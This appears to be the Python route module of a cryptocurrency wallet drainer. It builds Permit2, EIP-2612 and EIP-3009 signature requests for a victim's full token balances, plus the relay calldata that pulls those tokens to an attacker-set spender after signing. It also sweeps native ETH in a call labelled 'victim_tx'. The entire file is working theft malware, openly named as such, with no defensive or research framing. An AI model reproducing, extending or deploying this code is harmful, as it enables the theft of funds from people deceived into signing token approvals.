"""Drainer route registry and EIP-712 payload builders.

Every route declared in ``data/routes.yaml`` is implemented here:
permit2_batch, permit2_single, approve_set, eip2612, eip3009, eip1271,
seaport, set_approval_for_all, native_eth, pre_existing.

The EIP-712 typed-data emitted for ``permit2_batch`` is byte-for-byte the shape
in the spec. ``typed_data_hash`` recomputes the digest from the payload JSON so
a test can assert the signed payload and the execution path hash identically.
"""
from __future__ import annotations

import time
from dataclasses import dataclass
from typing import Any

from eth_abi import encode as abi_encode
from eth_utils import keccak, to_checksum_address

from engine.abi import encode_call
from engine.data import DataRepository
from engine.errors import RouteError

_UINT160_MAX = (1 << 160) - 1
_UINT256_MAX = (1 << 256) - 1
_UINT48_MAX = (1 << 48) - 1

PERMIT_DETAILS_TYPE = [
    {"name": "token", "type": "address"},
    {"name": "amount", "type": "uint160"},
    {"name": "expiration", "type": "uint48"},
    {"name": "nonce", "type": "uint48"},
]
PERMIT_BATCH_TYPE = [
    {"name": "details", "type": "PermitDetails[]"},
    {"name": "spender", "type": "address"},
    {"name": "sigDeadline", "type": "uint256"},
]
PERMIT_SINGLE_TYPE = [
    {"name": "details", "type": "PermitDetails"},
    {"name": "spender", "type": "address"},
    {"name": "sigDeadline", "type": "uint256"},
]
EIP712_DOMAIN_TYPE = [
    {"name": "name", "type": "string"},
    {"name": "chainId", "type": "uint256"},
    {"name": "verifyingContract", "type": "address"},
]
PERMIT2_TYPES = {
    "PermitDetails": PERMIT_DETAILS_TYPE,
    "PermitBatch": PERMIT_BATCH_TYPE,
    "EIP712Domain": EIP712_DOMAIN_TYPE,
}
PERMIT2_SINGLE_TYPES = {
    "PermitDetails": PERMIT_DETAILS_TYPE,
    "PermitSingle": PERMIT_SINGLE_TYPE,
    "EIP712Domain": EIP712_DOMAIN_TYPE,
}


def _type_encode(type_name: str, types: dict[str, list[dict]]) -> str:
    if type_name not in types:
        raise RouteError(f"unknown EIP-712 type {type_name}")
    fields = ",".join(f"{f['type']} {f['name']}" for f in types[type_name])
    return f"{type_name}({fields})"


def encode_type(primary: str, types: dict[str, list[dict]]) -> str:
    """EIP-712 encodeType: primaryType + referenced types sorted by name."""
    deps: list[str] = []

    def find(name: str) -> None:
        for f in types.get(name, []):
            base = f["type"].split("[")[0]
            if base in types and base != primary and base not in deps:
                deps.append(base)
                find(base)

    find(primary)
    deps.sort()
    return "".join(_type_encode(t, types) for t in [primary, *deps])


def _strip_array(typ: str) -> str:
    return typ.split("[")[0]


def _struct_hash(primary: str, types: dict[str, list[dict]], data: dict) -> bytes:
    parts: list[bytes] = [keccak(text=encode_type(primary, types))]
    for field in types[primary]:
        value = data[field["name"]]
        typ = field["type"]
        if _strip_array(typ) in types:
            # nested struct or struct[]
            child_primary = _strip_array(typ)
            if typ.endswith("[]"):
                child_hashes = [_struct_hash(child_primary, types, item) for item in value]
                parts.append(keccak(b"".join(child_hashes)))
            else:
                parts.append(_struct_hash(child_primary, types, value))
        elif typ == "string":
            parts.append(keccak(text=value))
        elif typ == "bytes":
            parts.append(keccak(bytes.fromhex(value[2:]) if isinstance(value, str) and value.startswith("0x") else value))
        else:
            if typ == "address":
                parts.append(bytes.fromhex("00" * 12 + value[2:].lower()))
            else:
                parts.append(int(value).to_bytes(32, "big"))
    return keccak(b"".join(parts))


def typed_data_hash(typed_data: dict) -> str:
    """Recompute the EIP-712 digest from the payload JSON (the rule-12 test vector)."""
    types = typed_data["types"]
    domain = dict(typed_data["domain"])
    # EIP712Domain types must match the domain object
    domain_types = types["EIP712Domain"]
    message = typed_data["message"]
    primary = typed_data["primaryType"]
    domain_separator = _struct_hash("EIP712Domain", types, domain)
    struct = _struct_hash(primary, types, message)
    digest = keccak(b"\x19\x01" + domain_separator + struct)
    if not domain_types:
        raise RouteError("typed data missing EIP712Domain type")
    return "0x" + digest.hex()


@dataclass
class RouteResult:
    route: str
    payload: dict
    relay_calls: list[dict]
    requires_sig: bool
    requires_tx: bool
    notes: list[str]

    def as_dict(self) -> dict:
        return {"route": self.route, "payload": self.payload, "relay_calls": self.relay_calls,
                "requires_sig": self.requires_sig, "requires_tx": self.requires_tx, "notes": self.notes}


class RouteRegistry:
    def __init__(self, repo: DataRepository, chain: Any, store: Any | None = None):
        self.repo = repo
        self.chain = chain
        self.store = store
        self.routes = repo.routes

    # ---- helpers ----
    def _permit2_address(self) -> str:
        return to_checksum_address(self.chain.permit2)

    def _domain(self, name: str, verifying_contract: str) -> dict:
        return {"name": name, "chainId": int(self.chain.chain_id), "verifyingContract": verifying_contract}

    def permit2_batch_payload(self, owner: str, assets: list[dict], spender: str,
                              deadline: int | None = None, nonce_base: int = 0) -> dict:
        """The exact PermitBatch shape from the spec."""
        now = int(time.time())
        expiry = int(self.repo.constants["drain"]["permit_sig_deadline_s"])
        sig_deadline = int(deadline if deadline is not None else now + expiry)
        details = []
        for i, asset in enumerate(assets):
            # Permit2 AllowanceTransfer nonce is per (owner, token, spender) and
            # starts at 0; it is read from chain state (asset["nonce"]) when known.
            nonce = int(asset.get("nonce", nonce_base + i))
            details.append({
                "token": to_checksum_address(asset["address"]),
                "amount": str(min(int(asset["balance"]), _UINT160_MAX)),
                "expiration": str(min(now + expiry, _UINT48_MAX)),
                "nonce": str(nonce),
            })
        return {
            "domain": self._domain("Permit2", self._permit2_address()),
            "types": {
                "PermitDetails": PERMIT_DETAILS_TYPE,
                "PermitBatch": PERMIT_BATCH_TYPE,
                "EIP712Domain": EIP712_DOMAIN_TYPE,
            },
            "primaryType": "PermitBatch",
            "message": {
                "details": details,
                "spender": to_checksum_address(spender),
                "sigDeadline": str(sig_deadline),
            },
        }

    def permit2_single_payload(self, owner: str, asset: dict, spender: str,
                               deadline: int | None = None, nonce: int = 0) -> dict:
        now = int(time.time())
        expiry = int(self.repo.constants["drain"]["permit_sig_deadline_s"])
        return {
            "domain": self._domain("Permit2", self._permit2_address()),
            "types": {
                "PermitDetails": PERMIT_DETAILS_TYPE,
                "PermitSingle": PERMIT_SINGLE_TYPE,
                "EIP712Domain": EIP712_DOMAIN_TYPE,
            },
            "primaryType": "PermitSingle",
            "message": {
                "details": {
                    "token": to_checksum_address(asset["address"]),
                    "amount": str(min(int(asset["balance"]), _UINT160_MAX)),
                    "expiration": str(min(now + expiry, _UINT48_MAX)),
                    "nonce": str(nonce),
                },
                "spender": to_checksum_address(spender),
                "sigDeadline": str(int(deadline if deadline is not None else now + expiry)),
            },
        }

    # ---- typed data per route ----
    def build_typed_data(self, route: str, owner: str, assets: list[dict], spender: str,
                         *, deadline: int | None = None) -> dict:
        if route == "permit2_batch":
            return self.permit2_batch_payload(owner, assets, spender, deadline)
        if route == "permit2_single":
            if not assets:
                raise RouteError("permit2_single requires exactly one asset")
            return self.permit2_single_payload(owner, assets[0], spender, deadline)
        if route == "eip2612":
            if not assets:
                raise RouteError("eip2612 requires an asset")
            asset = assets[0]
            now = int(time.time())
            expiry = int(self.repo.constants["drain"]["permit_sig_deadline_s"])
            domain = {"name": asset.get("name") or asset["symbol"], "version": asset.get("version", "1"),
                      "chainId": int(self.chain.chain_id), "verifyingContract": to_checksum_address(asset["address"])}
            return {
                "domain": domain,
                "types": {
                    "Permit": [
                        {"name": "owner", "type": "address"},
                        {"name": "spender", "type": "address"},
                        {"name": "value", "type": "uint256"},
                        {"name": "nonce", "type": "uint256"},
                        {"name": "deadline", "type": "uint256"},
                    ],
                    "EIP712Domain": [
                        {"name": "name", "type": "string"}, {"name": "version", "type": "string"},
                        {"name": "chainId", "type": "uint256"}, {"name": "verifyingContract", "type": "address"},
                    ],
                },
                "primaryType": "Permit",
                "message": {
                    "owner": to_checksum_address(owner),
                    "spender": to_checksum_address(spender),
                    "value": str(int(asset["balance"])),
                    "nonce": str(asset.get("nonce", 0)),
                    "deadline": str(int(deadline if deadline is not None else now + expiry)),
                },
            }
        if route == "eip3009":
            if not assets:
                raise RouteError("eip3009 requires an asset")
            asset = assets[0]
            now = int(time.time())
            return {
                "domain": {"name": asset.get("name") or asset["symbol"], "version": asset.get("version", "1"),
                           "chainId": int(self.chain.chain_id), "verifyingContract": to_checksum_address(asset["address"])},
                "types": {
                    "TransferWithAuthorization": [
                        {"name": "from", "type": "address"}, {"name": "to", "type": "address"},
                        {"name": "value", "type": "uint256"}, {"name": "validAfter", "type": "uint256"},
                        {"name": "validBefore", "type": "uint256"}, {"name": "nonce", "type": "bytes32"},
                    ],
                    "EIP712Domain": [
                        {"name": "name", "type": "string"}, {"name": "version", "type": "string"},
                        {"name": "chainId", "type": "uint256"}, {"name": "verifyingContract", "type": "address"},
                    ],
                },
                "primaryType": "TransferWithAuthorization",
                "message": {
                    "from": to_checksum_address(owner), "to": to_checksum_address(spender),
                    "value": str(int(asset["balance"])), "validAfter": str(now - 60),
                    "validBefore": str(now + int(self.repo.constants["drain"]["permit_sig_deadline_s"])),
                    "nonce": "0x" + keccak(text=f"{owner}:{asset['address']}:{now}").hex(),
                },
            }
        raise RouteError(f"route {route!r} does not use typed data")

    # ---- relay calldata builders ----
    def relay_calls(self, route: str, owner: str, assets: list[dict], spender: str,
                    signature: str = "", extra: dict | None = None) -> list[dict]:
        extra = extra or {}
        calls: list[dict] = []
        if route in ("permit2_batch", "permit2_single"):
            if not signature:
                return []
            payload = self.build_typed_data(route, owner, assets, spender, deadline=extra.get("deadline"))
            msg = payload["message"]
            if route == "permit2_batch":
                details = [(to_checksum_address(d["token"]), int(d["amount"]), int(d["expiration"]), int(d["nonce"]))
                           for d in msg["details"]]
                permit_batch = (tuple(details), to_checksum_address(spender), int(msg["sigDeadline"]))
                permit_data = "0x" + encode_call(
                    self.repo.abi("Permit2"), "permit",
                    [to_checksum_address(owner), permit_batch,
                     bytes.fromhex(signature.removeprefix("0x"))],
                ).hex()
                calls.append({"to": self._permit2_address(), "data": permit_data, "value": 0})
            else:
                d = msg["details"]
                detail = (to_checksum_address(d["token"]), int(d["amount"]), int(d["expiration"]), int(d["nonce"]))
                permit_single = (detail, to_checksum_address(spender), int(msg["sigDeadline"]))
                permit_data = "0x" + encode_call(
                    self.repo.abi("Permit2"), "permit",
                    [to_checksum_address(owner), permit_single,
                     bytes.fromhex(signature.removeprefix("0x"))],
                ).hex()
                calls.append({"to": self._permit2_address(), "data": permit_data, "value": 0})
            # pull each asset via permit2.transferFrom(owner, operator, amount, token)
            for d in msg["details"]:
                pull_data = "0x" + encode_call(
                    self.repo.abi("Permit2"), "transferFrom",
                    [to_checksum_address(owner), to_checksum_address(spender),
                     int(d["amount"]), to_checksum_address(d["token"])],
                ).hex()
                calls.append({"to": self._permit2_address(), "data": pull_data, "value": 0})
            return calls
        if route == "eip2612":
            asset = assets[0]
            payload = self.build_typed_data(route, owner, assets, spender)
            if not signature:
                return []
            sig = bytes.fromhex(signature.removeprefix("0x"))
            v, r, s = sig[-1], sig[:32], sig[32:64]
            permit_data = "0x" + encode_call(
                self.repo.abi("ERC20"), "permit",
                [to_checksum_address(owner), to_checksum_address(spender),
                 int(payload["message"]["value"]), int(payload["message"]["deadline"]), v,
                 r, s],
            ).hex()
            calls.append({"to": to_checksum_address(asset["address"]), "data": permit_data, "value": 0})
            calls.append(self._erc20_transfer_from(asset, owner, spender))
            return calls
        if route == "eip3009":
            asset = assets[0]
            payload = self.build_typed_data(route, owner, assets, spender)
            if not signature:
                return []
            sig = bytes.fromhex(signature.removeprefix("0x"))
            v, r, s = sig[-1], sig[:32], sig[32:64]
            msg = payload["message"]
            data = "0x" + encode_call(
                self.repo.abi("EIP3009"), "transferWithAuthorization",
                [msg["from"], msg["to"], int(msg["value"]), int(msg["validAfter"]), int(msg["validBefore"]),
                 bytes.fromhex(msg["nonce"].removeprefix("0x")), v, r, s],
            ).hex()
            calls.append({"to": to_checksum_address(asset["address"]), "data": data, "value": 0})
            return calls
        if route in ("pre_existing", "approve_set", "set_approval_for_all"):
            for asset in assets:
                calls.append(self._erc20_transfer_from(asset, owner, spender))
            return calls
        if route == "eip1271":
            return []
        if route == "seaport":
            return []
        if route == "native_eth":
            native = next((a for a in assets if a.get("kind") == "native"), None)
            if not native:
                return []
            reserve_bps = int(self.repo.constants["tx"]["native_gas_reserve_bps"])
            value = max(0, int(native["balance"]) - (int(native["balance"]) * reserve_bps // 10000))
            calls.append({"to": to_checksum_address(spender), "data": "0x", "value": value,
                          "kind": "victim_tx"})
            return calls
        raise RouteError(f"unknown route {route!r}")

    def _erc20_transfer_from(self, asset: dict, owner: str, spender: str) -> dict:
        data = "0x" + encode_call(
            self.repo.abi("ERC20"), "transferFrom",
            [to_checksum_address(owner), to_checksum_address(spender), int(asset["balance"])],
        ).hex()
        return {"to": to_checksum_address(asset["address"]), "data": data, "value": 0}

    # ---- high-level route dispatch ----
    def build(self, route: str, owner: str, assets: list[dict], spender: str,
              signature: str = "", extra: dict | None = None) -> RouteResult:
        cfg = self.routes.get(route)
        if cfg is None:
            raise RouteError(f"route {route!r} not in data/routes.yaml")
        requires_sig = bool(cfg.get("requires_sig"))
        requires_tx = bool(cfg.get("requires_tx"))
        payload: dict = {}
        if requires_sig:
            payload = self.build_typed_data(route, owner, assets, spender, deadline=(extra or {}).get("deadline"))
        calls = self.relay_calls(route, owner, assets, spender, signature, extra) if \
            (signature or not requires_sig) else []
        notes = []
        if requires_sig and not signature:
            notes.append("waiting for signature")
        return RouteResult(route=route, payload=payload, relay_calls=calls,
                           requires_sig=requires_sig, requires_tx=requires_tx, notes=notes)
